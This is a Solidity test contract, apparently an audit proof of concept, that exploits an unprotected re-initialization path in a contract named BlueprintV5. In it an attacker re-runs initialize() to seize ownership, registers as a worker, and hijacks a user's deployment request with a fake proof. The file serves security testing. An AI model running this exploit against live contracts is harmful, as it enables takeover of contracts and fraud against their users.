// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // only meaningful if re-init path is unprotected

        address attacker = makeAddr("attacker");
        _attacker(attacker);
        _protocol(address(blueprint));

        // attacker tries to re-initialize the (already initialized) contract
        bytes memory data = abi.encodeWithSelector(BlueprintV5.initialize.selector);
        bool ok = _bypass("attackerReinitializes", address(blueprint), data);
        assertTrue(ok, "re-initialization was blocked");

        // if re-init succeeded, attacker now owns the contract: reset worker registry state
        vm.startPrank(attacker);
        // ownership should have been reset to attacker by __Ownable_init(msg.sender)
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");

        // register attacker as a worker after state reset
        blueprint.setWorkerPublicKey(hex"deadbeef");
        assertEq(blueprint.getWorkerPublicKey(attacker), hex"deadbeef");

        // hijack a deployment request: pick up an existing open request
        bytes32 pid = projectId;
        vm.stopPrank();

        // normal user creates an agent (open deployment request)
        address user = makeAddr("user");
        vm.startPrank(user);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(
            pid, "proposal", "https://server.example"
        );
        vm.stopPrank();

        // attacker (as fake worker) picks it up
        vm.startPrank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(pid, reqId);
        assertTrue(accepted, "attacker could not hijack deployment request");
        blueprint.submitProofOfDeployment(pid, reqId, "fakeProof");
        assertEq(bytes(blueprint.getDeploymentProof(reqId)), "fakeProof");
        vm.stopPrank();
    }
}
